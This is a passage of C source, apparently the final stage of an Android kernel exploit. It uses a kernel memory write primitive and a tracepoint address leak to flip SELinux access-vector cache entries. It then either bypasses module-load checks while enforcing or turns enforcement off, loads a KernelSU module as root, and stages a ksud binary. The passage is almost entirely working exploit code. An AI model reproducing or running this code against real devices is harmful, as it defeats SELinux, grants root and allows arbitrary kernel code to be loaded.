		mark("r2_target3");
		close_round_fds();
		goto out;
	}

	/* ---------- Round 2 prep: 24B perf buffer -> AVC node flip ---------- */
	uint64_t dummy_v = 0x4141414141414141ULL;
	uint8_t name2[278];
	make_name(name2, 'K');
	if (do_t1(name2) != 0) { rc = 22; goto out; }
	if (fill_and_probe() != 0) { rc = 42; goto out; }
	mark("r2_groom");
	void *map1 = NULL;
	uint64_t slot2_1 = 0;
	if (six_step(name2, "b", dummy_v, perf1, &map1, &slot2_1) != 0) { rc = 23; goto out; }
	mark("r2_six");
	writer_t w1 = { perf1, 24, 0, slot2_1, map1 };
	uint64_t regs_flip[15];
	memset(regs_flip, 0, sizeof regs_flip);
	regs_flip[0] = 1;

	uint64_t nodes[32];
	int nnew = 0, nrep = 0, ferr = 0;
	int offx = 0;
	int enforce_off_active = 0;
	int enf_fd = -1;

	if (g_enfroute) {
		/* ---------- enforcing route: no permissive window ---------- *
		 * Round 1 kept the real shell tsec (uid=2/euid=2/fsuid=0, full
		 * caps).  Flip the two (shell,shell) AVC deny nodes so
		 * capable(CAP_SYS_MODULE) and the system:module_load check
		 * pass while enforcing=1, then init_module() the image from
		 * memory. */
		if (!g_enftest_img || !g_enftest_len) {
			logf("enfroute: no module image\n");
			rc = 62;
			goto route_done;
		}
		mark("enf_avc_start");
		enf_raise_avc_threshold(&w1, regs_flip);
		mark("enf_thresh");
		if (enf_avc_ensure(&w1, regs_flip) != 0) {
			rc = 63;
			goto route_done;
		}
		mark("enf_avc");
		trace_quiesce();
		init_trace_setup();
		int loaded = 0;
		long lr = -999;
		int le = 0;
		for (int attempt = 0; attempt < 10 && !loaded; attempt++) {
			errno = 0;
			lr = syscall(SYS_init_module, g_enftest_img, g_enftest_len,
				     g_ksu_params);
			le = errno;
			logf("enf init_module attempt=%d r=%ld errno=%d len=%zu\n",
			     attempt, lr, le, g_enftest_len);
			if (lr == 0) {
				loaded = 1;
				break;
			}
			if (lr == -1 && le == EEXIST) {
				logf("enf init_module EEXIST (module already loaded)\n");
				loaded = 2;
				break;
			}
			if (lr == -1 && (le == EPERM || le == EACCES)) {
				trace_reenable();
				if (enf_avc_ensure(&w1, regs_flip) != 0)
					break;
				trace_quiesce();
				continue;
			}
			break;
		}
		if (!loaded) {
			logf("enf init_module FAILED r=%ld errno=%d\n", lr, le);
			rc = 64;
			goto route_done;
		}
		mark("module_loaded");
		init_trace_dump();
		{
			char ctx[128];
			int n = read_file("/proc/self/attr/current", ctx, sizeof ctx);
			if (n > 0) { char *nl = strchr(ctx, '\n'); if (nl) *nl = 0; }
			logf("enf post-load: uid=%d euid=%d ctx=%s loaded=%d\n",
			     getuid(), geteuid(), n > 0 ? ctx : "?", loaded);
		}
		if (loaded == 1) {
			(void)setresuid(0, 0, 0);
			if (g_avc_thresh_raised) {
				int tfd = open("/sys/fs/selinux/avc/cache_threshold",
					       O_WRONLY | O_CLOEXEC);
				if (tfd >= 0) {
					errno = 0;
					ssize_t tr = write(tfd, "512", 3);
					logf("  avcthresh restore 512 r=%zd errno=%d\n", tr, errno);
					close(tfd);
				} else {
					logf("  avcthresh restore open fail errno=%d\n", errno);
				}
			}
			/* Launch the manager as early as possible; the child runs
			 * concurrently with the rest of the engine teardown. */
			if (g_no_launch) {
				logf("enf launcher skipped (--no-launch)\n");
			} else {
				pid_t lp = enf_spawn_launcher();
				if (lp < 0)
					logf("enf launcher fork failed errno=%d\n", errno);
				else
					logf("enf launcher pid=%d\n", (int)lp);
			}
			if (g_ksud_path) {
				/* 7 MB ksud copy + label takes ~14 ms; do it in a
				 * child so the engine itself can exit right away
				 * (the outer script uses the bundle ksud, not
				 * /data/adb/ksud, for the takeover). */
				pid_t pk = fork();
				if (pk == 0) {
					widen_affinity();
					int ok = (stage_ksud(g_ksud_path) == 0);
					if (ok)
						label_ksud("/data/adb/ksud");
					_exit(ok ? 0 : 1);
				}
				if (pk < 0) {
					if (stage_ksud(g_ksud_path) == 0) {
						label_ksud("/data/adb/ksud");
						mark("ksud_staged");
					} else {
						logf("enf stage ksud failed\n");
					}
				} else {
					logf("enf ksud stager pid=%d\n", (int)pk);
				}
			}
		}
		rc = 0;
		goto route_done;
	}

	/* ---------- permissive route: flip the SECURITY avc_node ---------- *
	 * Writing 0 to /sys/fs/selinux/enforce needs a fresh AVC entry for
	 * (shell, security, SECURITY) named by sel_write_enforce(); unlike the
	 * capability class, that key is not created by shell process startup.
	 * Leak its avc_node address from the kmem_cache_alloc tracepoint, flip
	 * it to AVD_FLAGS_PERMISSIVE, and retry the write: avc_denied() then
	 * grants SETENFORCE via avc_update_node() and enforcing is turned off.
	 * finit_module() succeeds under permissive mode, and writing 1 back
	 * restores enforcing and flushes the AVC cache. */
	enf_fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
	int enf_e = errno;
	logf("enforce open: fd=%d errno=%d\n", enf_fd, enf_e);
	if (enf_fd < 0) { rc = 50; goto route_done; }
	/* warm the FILE-class avc entry with the same value (no sel check) */
	{
		errno = 0;
		ssize_t dw = write(enf_fd, "1", 1);
		int de = errno;
		logf("enforce dummy 1: r=%zd errno=%d\n", dw, de);
		if (dw != 1) { rc = 51; goto route_done; }
		drain();
	}

	int en_st = 0; /* 0 = write/poll, 1 = flip nodeS, 2 = retry write */
	uint64_t nodeS = 0;
	int waits = 0, flip_try = 0;
	for (int iter = 0; iter < 2000 && en_st != 3; iter++) {
		if (en_st == 1) {
			if (!nodeS) { en_st = 0; continue; }
			int wrt = write_one_target(&w1, nodeS + 12, regs_flip, &offx);
			if (wrt != 0) {
				flip_try++;
				if (flip_try < 4) {
					logf("  flip nodeS=%#llx failed (%d), retry %d\n",
					     (unsigned long long)nodeS, wrt, flip_try);
					continue;
				}
				logf("  flip nodeS=%#llx FAILED (%d) — wait AVC reclaim\n",
				     (unsigned long long)nodeS, wrt);
				nodeS = 0;
				en_st = 0;
				flip_try = 0;
				usleep(500);
				waits++;
				continue;
			}
			flip_try = 0;
			mark("flipS_sent");
			logf("flipped nodeS=%#llx off=%#x head=%llu\n",
			     (unsigned long long)nodeS, offx,
			     (unsigned long long)w1.head);
			en_st = 2;
			continue;
		}
		ssize_t wr = enforce_write_leak(enf_fd, "0", nodes, 32, &nnew, &nrep, &ferr);
		if (wr == 1) { en_st = 3; break; }
		if (wr < 0 && ferr == EACCES) {
			if (nnew >= 1) {
				nodeS = nodes[nnew - 1];
				logf("enforce set0: EACCES iter=%d new nodeS=%#llx\n",
				     iter, (unsigned long long)nodeS);
				en_st = 1;
				continue;
			}
			waits++;
			if (waits <= 4 || (waits % 200) == 0)
				logf("enforce set0: cached denied node, wait %d\n", waits);
			usleep(500);
			continue;
		}
		logf("  unexpected enforce write result r=%zd errno=%d\n", wr, ferr);
		rc = 54;
		break;
	}
	if (en_st != 3) {
		logf("enforce off failed st=%d rc=%d waits=%d\n", en_st, rc, waits);
		if (!rc) rc = 53;
		goto route_done;
	}
	if (waits)
		logf("  enforce off completed after %d wait rounds\n", waits);
	mark("enforce_off");
	enforce_off_active = 1;

	drain();
	if (g_ksud_path) {
		if (stage_ksud(g_ksud_path) != 0) {
			rc = 57;
			goto route_done;
		}
		mark("ksud_staged");
	}
	if (g_bundle_dir) {
		if (finish_kopatch() != 0) {
			rc = 58;
			goto route_done;
		}
		mark("kopatch");
	}
	drain();
	if (load_manager_ko(g_bundle_dir != NULL) != 0) {
		rc = 55;
		goto route_done;
	}
	drain();
	{
		char ctx[128];
		int n = read_file("/proc/self/attr/current", ctx, sizeof ctx);
		if (n > 0) {
			char *nl = strchr(ctx, '\n');
			if (nl)
				*nl = 0;
		}
		logf("post-load: uid=%d euid=%d ctx=%s\n",
		     getuid(), geteuid(), n > 0 ? ctx : "?");
	}
	if (g_ksud_path)
		label_ksud("/data/adb/ksud");
	mark("module_loaded");

	errno = 0;
	ssize_t rw = write(enf_fd, "1", 1);
	int re = errno;
	drain();
	logf("enforce restore 1: r=%zd errno=%d\n", rw, re);
	if (rw != 1) { rc = 56; goto route_done; }
	enforce_off_active = 0;
	mark("enforce_on");
	close(enf_fd);
	enf_fd = -1;

route_done:
	if (enforce_off_active && enf_fd >= 0) {
		errno = 0;
		ssize_t er = write(enf_fd, "1", 1);
		logf("  enforce restore on error: r=%zd errno=%d\n", er, errno);
	}
	{
		char mb[4096];
		int n = read_file("/proc/modules", mb, sizeof mb);
		logf("/proc/modules len=%d has_mini=%d has_kernelsu=%d\n", n,
		     strstr(mb, "mini") != NULL,
		     strstr(mb, "kernelsu") != NULL);
		n = read_file("/sys/fs/selinux/enforce", mb, 64);
		if (n > 0)
			logf("enforce=%s", mb);
	}
	if (rc == 0)
		mark("done");
	close_round_fds();

out:
	if (g_kopatch_pid > 0) {
		int st = 0;
		(void)waitpid(g_kopatch_pid, &st, 0);
		g_kopatch_pid = -1;
	}
	mark("end");
	if (g_cleaner_pid > 0) {
		/* Parent cred may carry a fake SID (no tracefs/file writes):
		 * hand the log + trigger names to the shell-cred cleaner child,
		 * which runs cleanup() and writes everything to stdout. */
		finish_cleaner();
		log_flush();
		return rc;
	}
	cleanup();
	dump_marks();
	log_flush();
	return rc;
}
